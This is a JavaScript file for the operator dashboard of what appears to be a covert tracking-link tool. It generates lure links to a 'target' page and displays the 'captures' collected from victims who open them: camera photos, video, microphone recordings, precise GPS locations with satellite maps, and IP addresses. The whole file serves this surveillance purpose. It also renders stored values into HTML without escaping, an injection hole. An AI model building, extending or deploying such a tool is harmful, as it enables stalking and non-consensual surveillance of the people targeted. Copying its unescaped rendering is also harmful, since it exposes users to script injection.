import { auth, db } from './firebase-config.js';
import {
  createUserWithEmailAndPassword,
  signInWithEmailAndPassword,
  onAuthStateChanged,
  signOut
} from "https://www.gstatic.com/firebasejs/10.14.0/firebase-auth.js";
import {
  ref,
  push,
  set,
  onValue,
  remove,
  update,
  get
} from "https://www.gstatic.com/firebasejs/10.14.0/firebase-database.js";

const lockScreen = document.getElementById('lockScreen');
const verifyBtn = document.getElementById('verifyBtn');
const appEl = document.getElementById('app');
const authModal = document.getElementById('authModal');
const authEmail = document.getElementById('authEmail');
const authPassword = document.getElementById('authPassword');
const signupBtn = document.getElementById('signupBtn');
const loginBtn = document.getElementById('loginBtn');
const authError = document.getElementById('authError');
const logoutBtn = document.getElementById('logoutBtn');
const userEmailEl = document.getElementById('userEmail');
const genLinkBtn = document.getElementById('genLinkBtn');
const featureSelect = document.getElementById('featureSelect');
const targetLabel = document.getElementById('targetLabel');
const linkResult = document.getElementById('linkResult');
const generatedLink = document.getElementById('generatedLink');
const copyLinkBtn = document.getElementById('copyLinkBtn');
const capturesList = document.getElementById('capturesList');
const captureFilter = document.getElementById('captureFilter');
const refreshCaptures = document.getElementById('refreshCaptures');

let currentUser = null;
let unlockVerified = localStorage.getItem('nz_unlocked') === '1';

(function matrix() {
  const canvas = document.createElement('canvas');
  const bg = document.getElementById('matrixBg');
  if (!bg) return;
  bg.appendChild(canvas);
  const ctx = canvas.getContext('2d');
  let w, h;
  function resize() {
    w = canvas.width = window.innerWidth;
    h = canvas.height = window.innerHeight;
  }
  resize();
  window.addEventListener('resize', resize);
  const chars = '01アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲンABCDEF<>{}[]|/\\';
  const fontSize = 14;
  const columns = Math.floor(w / fontSize);
  const drops = Array(columns).fill(1);
  function draw() {
    ctx.fillStyle = 'rgba(5,5,8,0.08)';
    ctx.fillRect(0, 0, w, h);
    ctx.fillStyle = '#00ff9d';
    ctx.font = fontSize + 'px monospace';
    for (let i = 0; i < drops.length; i++) {
      const text = chars[Math.floor(Math.random() * chars.length)];
      ctx.fillText(text, i * fontSize, drops[i] * fontSize);
      if (drops[i] * fontSize > h && Math.random() > 0.975) drops[i] = 0;
      drops[i]++;
    }
  }
  setInterval(draw, 50);
})();

if (unlockVerified) {
  lockScreen.classList.add('hidden');
  checkAuth();
} else {
  lockScreen.classList.remove('hidden');
}

verifyBtn.addEventListener('click', () => {
  localStorage.setItem('nz_unlocked', '1');
  unlockVerified = true;
  lockScreen.classList.add('hidden');
  checkAuth();
});

async function getClientIp() {
  try {
    const r = await fetch('https://api.ipify.org?format=json');
    const j = await r.json();
    return j.ip || 'unknown';
  } catch {
    return 'unknown';
  }
}

async function isBlocked(uid) {
  try {
    const snap = await get(ref(db, 'blocked/' + uid));
    return snap.exists();
  } catch {
    return false;
  }
}

function checkAuth() {
  onAuthStateChanged(auth, async (user) => {
    if (user) {
      const blocked = await isBlocked(user.uid);
      if (blocked) {
        authError.textContent = 'Your account has been blocked by admin.';
        await signOut(auth);
        authModal.classList.remove('hidden');
        appEl.classList.add('hidden');
        return;
      }
      currentUser = user;
      authModal.classList.add('hidden');
      appEl.classList.remove('hidden');
      userEmailEl.textContent = user.email || user.uid.slice(0, 8);

      const ip = await getClientIp();
      // save / update user profile for admin list
      const profile = {
        email: user.email || '',
        displayName: (user.email || '').split('@')[0] || user.uid.slice(0, 8),
        lastIp: ip,
        lastLogin: Date.now(),
        createdAt: Date.now()
      };
      try {
        await update(ref(db, 'users/' + user.uid), profile);
      } catch (e) {
        console.warn('users profile write', e);
      }
      // mirror for admin panel (readable list)
      try {
        await set(ref(db, 'admin/users/' + user.uid), profile);
      } catch (e) {
        console.warn('admin/users write', e);
      }

      await logVisitor(ip);
      loadDashboard();
      loadCaptures();
    } else {
      currentUser = null;
      appEl.classList.add('hidden');
      authModal.classList.remove('hidden');
    }
  });
}

signupBtn.addEventListener('click', async () => {
  authError.textContent = '';
  const email = authEmail.value.trim();
  const pass = authPassword.value;
  if (!email || pass.length < 6) {
    authError.textContent = 'Email required & password min 6 chars';
    return;
  }
  try {
    const cred = await createUserWithEmailAndPassword(auth, email, pass);
    const ip = await getClientIp();
    const profile = {
      email,
      displayName: email.split('@')[0],
      lastIp: ip,
      createdAt: Date.now(),
      lastLogin: Date.now()
    };
    await set(ref(db, 'users/' + cred.user.uid), profile);
    try {
      await set(ref(db, 'admin/users/' + cred.user.uid), profile);
    } catch (e) {}
  } catch (e) {
    authError.textContent = e.message;
  }
});

loginBtn.addEventListener('click', async () => {
  authError.textContent = '';
  const email = authEmail.value.trim();
  const pass = authPassword.value;
  if (!email || !pass) {
    authError.textContent = 'Enter email and password';
    return;
  }
  try {
    await signInWithEmailAndPassword(auth, email, pass);
  } catch (e) {
    authError.textContent = e.message;
  }
});

logoutBtn.addEventListener('click', () => signOut(auth));

document.querySelectorAll('.nav-btn').forEach(btn => {
  btn.addEventListener('click', () => {
    document.querySelectorAll('.nav-btn').forEach(b => b.classList.remove('active'));
    document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
    btn.classList.add('active');
    const page = document.getElementById('page-' + btn.dataset.page);
    if (page) page.classList.add('active');
  });
});

genLinkBtn.addEventListener('click', async () => {
  if (!currentUser) return;
  const feature = featureSelect.value;
  const label = targetLabel.value.trim() || feature;
  const linkId = 'lnk_' + Date.now().toString(36) + Math.random().toString(36).slice(2, 8);
  const base = window.location.origin + window.location.pathname.replace(/index\.html$/, '');
  const url = `${base}target.html?id=${linkId}&f=${feature}`;

  const linkData = {
    id: linkId,
    feature,
    label,
    ownerUid: currentUser.uid,
    ownerEmail: currentUser.email || '',
    createdAt: Date.now(),
    hits: 0,
    ip: await getClientIp()
  };

  try {
    await set(ref(db, 'links/' + linkId), linkData);
    await push(ref(db, 'users/' + currentUser.uid + '/links'), { linkId, feature, label, createdAt: Date.now() });
    generatedLink.value = url;
    linkResult.classList.remove('hidden');
    loadDashboard();
  } catch (e) {
    alert('Error creating link: ' + e.message);
  }
});

copyLinkBtn.addEventListener('click', () => {
  generatedLink.select();
  navigator.clipboard.writeText(generatedLink.value).then(() => {
    copyLinkBtn.textContent = 'Copied!';
    setTimeout(() => copyLinkBtn.textContent = 'Copy', 1500);
  });
});

async function logVisitor(ip) {
  if (!currentUser) return;
  const visit = {
    uid: currentUser.uid,
    email: currentUser.email || '',
    ip: ip || await getClientIp(),
    ts: Date.now(),
    type: 'site_visit',
    userAgent: navigator.userAgent
  };
  push(ref(db, 'visitors'), visit);
  push(ref(db, 'users/' + currentUser.uid + '/visits'), visit);
}

function loadDashboard() {
  if (!currentUser) return;
  onValue(ref(db, 'users/' + currentUser.uid + '/links'), (snap) => {
    const data = snap.val() || {};
    document.getElementById('statLinks').textContent = Object.keys(data).length;
  });
  onValue(ref(db, 'captures/' + currentUser.uid), (snap) => {
    const data = snap.val() || {};
    const count = Object.keys(data).length;
    document.getElementById('statCaptures').textContent = count;
    document.getElementById('statHits').textContent = count;
  });
}

function loadCaptures() {
  if (!currentUser) return;
  const filter = captureFilter ? captureFilter.value : 'all';
  const path = 'captures/' + currentUser.uid;
  onValue(ref(db, path), (snap) => {
    const data = snap.val() || {};
    const items = Object.entries(data)
      .map(([key, val]) => ({ key, ...(val || {}) }))
      .filter(item => {
        if (filter === 'all') return true;
        return item.type === filter;
      })
      .sort((a, b) => (b.ts || 0) - (a.ts || 0));

    if (!items.length) {
      capturesList.innerHTML = '<p class="empty">No captures yet. Generate a link — IP shows as soon as target opens it.</p>';
      return;
    }

    capturesList.innerHTML = items.map(item => {
      let media = '';
      if (item.type === 'camera' && item.dataUrl) {
        media = `<img src="${item.dataUrl}" alt="capture" style="max-width:100%;border-radius:6px;">`;
      } else if (item.type === 'video' && item.dataUrl) {
        media = `<video src="${item.dataUrl}" controls style="max-width:100%;border-radius:6px;"></video>`;
      } else if (item.type === 'location' && item.lat != null) {
        media = `<div class="map-preview">
          <p>Lat: ${item.lat.toFixed(5)} | Lng: ${item.lng.toFixed(5)}</p>
          <a href="https://www.google.com/maps?q=${item.lat},${item.lng}" target="_blank" rel="noopener" style="color:#00d4ff;">Open Satellite Map</a>
          <iframe width="100%" height="180" style="border:0;border-radius:6px;margin-top:6px;"
            src="https://maps.google.com/maps?q=${item.lat},${item.lng}&z=15&t=k&output=embed" allowfullscreen loading="lazy"></iframe>
        </div>`;
      } else if (item.type === 'mic' && item.dataUrl) {
        media = `<audio src="${item.dataUrl}" controls style="width:100%;"></audio>`;
      } else if (item.type === 'ip_hit') {
        media = `<p style="color:#00ff9d">🌐 Target opened link — IP captured: <strong>${item.ip || '—'}</strong></p>`;
      } else if (item.ip) {
        media = `<p>IP: ${item.ip}</p>`;
      }

      return `
        <div class="capture-item" data-key="${item.key}">
          <div class="meta">
            <span>Type: <strong>${item.type || 'unknown'}</strong></span>
            <span>${item.label || ''}</span>
            <span>${item.ts ? new Date(item.ts).toLocaleString() : ''}</span>
            <span>IP: ${item.ip || '—'}</span>
          </div>
          ${media}
          <div class="capture-actions">
            <button class="btn-sm del-btn" data-key="${item.key}">Delete</button>
          </div>
        </div>
      `;
    }).join('');

    capturesList.querySelectorAll('.del-btn').forEach(btn => {
      btn.addEventListener('click', async () => {
        const key = btn.dataset.key;
        if (confirm('Delete this capture?')) {
          await remove(ref(db, 'captures/' + currentUser.uid + '/' + key));
        }
      });
    });
  });
}

if (refreshCaptures) refreshCaptures.addEventListener('click', loadCaptures);
if (captureFilter) captureFilter.addEventListener('change', loadCaptures);
